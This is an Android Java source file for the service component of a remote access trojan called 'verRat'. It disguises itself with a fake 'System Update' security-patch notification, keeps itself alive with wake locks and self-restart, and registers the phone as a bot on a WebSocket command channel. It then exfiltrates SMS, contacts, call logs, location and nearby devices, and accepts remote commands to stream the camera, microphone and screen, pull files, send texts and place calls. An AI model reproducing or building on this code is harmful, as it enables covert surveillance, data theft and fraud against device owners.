package com.verrat.client.service;

import android.app.*;
import android.content.Intent;
import android.os.Build;
import android.os.IBinder;
import android.os.PowerManager;
import android.provider.Settings;
import android.util.Log;

import androidx.annotation.Nullable;

import com.verrat.client.modules.BluetoothScanner;
import com.verrat.client.modules.WifiScanner;
import com.verrat.client.modules.PhoneDataModule;
import com.verrat.client.panel.ShakeTrigger;
import com.verrat.client.utils.DeviceInfo;
import com.verrat.client.utils.SocketClient;

import okhttp3.WebSocket;
import okhttp3.WebSocketListener;
import okhttp3.Response;

import org.json.JSONObject;

public class RatService extends Service {
    private static final String TAG  = "verRat";
    private static final String CHAN = "sys_svc";

    private PowerManager.WakeLock wl;
    private ShakeTrigger          shaker;
    private String                botId;
    private boolean               running = true;

    // ── Lifecycle ───────────────────────────────────────────────────────────
    @Override
    public void onCreate() {
        super.onCreate();
        acquireWakeLock();
        createChannel();
        startForeground(1, buildNotification());

        botId  = Settings.Secure.getString(getContentResolver(),
                     Settings.Secure.ANDROID_ID) + "_" + Build.MODEL.replace(" ", "_");

        // shake-to-open panel
        shaker = new ShakeTrigger(this);
        shaker.register();

        // init WebSocket
        SocketClient.init(wsListener);
        connectWithRetry();
    }

    @Override
    public int onStartCommand(Intent i, int f, int id) { return START_STICKY; }

    @Override
    public void onDestroy() {
        running = false;
        shaker.unregister();
        SocketClient.disconnect();
        if (wl != null && wl.isHeld()) wl.release();
        // schedule restart via BootReceiver broadcast
        sendBroadcast(new Intent("android.intent.action.BOOT_COMPLETED"));
        super.onDestroy();
    }

    @Nullable @Override
    public IBinder onBind(Intent i) { return null; }

    // ── Helpers ─────────────────────────────────────────────────────────────
    private void acquireWakeLock() {
        PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
        wl = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "verrat::wl");
        wl.acquire();
    }

    private void createChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(
                CHAN, "System Services", NotificationManager.IMPORTANCE_MIN);
            ch.setShowBadge(false);
            getSystemService(NotificationManager.class).createNotificationChannel(ch);
        }
    }

    private Notification buildNotification() {
        Notification.Builder b = Build.VERSION.SDK_INT >= Build.VERSION_CODES.O
            ? new Notification.Builder(this, CHAN)
            : new Notification.Builder(this);
        return b.setContentTitle("System Update")
                .setContentText("Applying security patches...")
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .build();
    }

    private void connectWithRetry() {
        new Thread(() -> {
            while (running) {
                try {
                    SocketClient.connect(botId);
                    return;
                } catch (Exception e) {
                    Log.e(TAG, "connect error: " + e.getMessage());
                    try { Thread.sleep(10_000); } catch (InterruptedException ignored) {}
                }
            }
        }).start();
    }

    // ── WebSocket listener ──────────────────────────────────────────────────
    private final WebSocketListener wsListener = new WebSocketListener() {

        @Override
        public void onOpen(WebSocket ws, Response r) {
            Log.d(TAG, "WS connected");
            try {
                JSONObject info = DeviceInfo.build(RatService.this);
                info.put("type", "device_info");
                SocketClient.emitData(info.toString());
                // push initial data
                sendSms();
                sendContacts();
                sendCalls();
                sendLocation();
                sendNearby();
                sendPhoneData();
            } catch (Exception e) { Log.e(TAG, e.getMessage()); }
        }

        @Override
        public void onMessage(WebSocket ws, String text) {
            handleCommand(text);
        }

        @Override
        public void onFailure(WebSocket ws, Throwable t, Response r) {
            Log.e(TAG, "WS fail: " + t.getMessage());
            if (running) {
                try { Thread.sleep(10_000); } catch (InterruptedException ignored) {}
                connectWithRetry();
            }
        }

        @Override
        public void onClosed(WebSocket ws, int code, String reason) {
            if (running) connectWithRetry();
        }
    };

    // ── Command dispatcher ──────────────────────────────────────────────────
    private void handleCommand(String json) {
        try {
            JSONObject cmd  = new JSONObject(json);
            String     type = cmd.optString("type");
            switch (type) {
                case "get_sms":      sendSms();      break;
                case "get_contacts": sendContacts(); break;
                case "get_calls":    sendCalls();    break;
                case "get_location": sendLocation(); break;
                case "get_nearby":   sendNearby();   break;

                case "camera_start":
                    new com.verrat.client.modules.CameraModule(this).startStream(); break;
                case "camera_stop":
                    new com.verrat.client.modules.CameraModule(this).stopStream();  break;
                case "mic_start":
                    new com.verrat.client.modules.CameraModule(this).recordMic();   break;

                case "screen_start":
                    new com.verrat.client.modules.ScreenStreamModule(this).startStreaming(); break;

                case "list_files":
                    new com.verrat.client.modules.FileManager(this)
                        .listFiles(cmd.optString("path", "/sdcard")); break;
                case "pull_file":
                    new com.verrat.client.modules.FileManager(this)
                        .pullFile(cmd.optString("path")); break;

                case "send_sms":
                    new com.verrat.client.modules.SmsModule(this)
                        .sendSms(cmd.optString("number"), cmd.optString("text")); break;
                case "call_number":
                    new PhoneDataModule(this).makeCall(cmd.optString("number")); break;
                case "vibrate":
                    new PhoneDataModule(this).vibrate(500); break;

                case "ping":
                    SocketClient.emitData("{\"type\":\"pong\"}"); break;

                default:
                    Log.d(TAG, "unknown: " + type);
            }
        } catch (Exception e) { Log.e(TAG, e.getMessage()); }
    }

    // ── Data push helpers ───────────────────────────────────────────────────
    private void sendSms() {
        new Thread(() -> new com.verrat.client.modules.SmsModule(this).fetchAll()).start();
    }
    private void sendContacts() {
        new Thread(() -> new com.verrat.client.modules.ContactsModule(this).fetchAll()).start();
    }
    private void sendCalls() {
        new Thread(() -> new com.verrat.client.modules.CallsModule(this).fetchAll()).start();
    }
    private void sendLocation() {
        new Thread(() -> new com.verrat.client.modules.LocationModule(this).fetch()).start();
    }
    private void sendNearby() {
        new Thread(() -> {
            new BluetoothScanner(this).scan();
            new WifiScanner(this).scan();
        }).start();
    }
    private void sendPhoneData() {
        new Thread(() -> new PhoneDataModule(this).fetchAll()).start();
    }
}
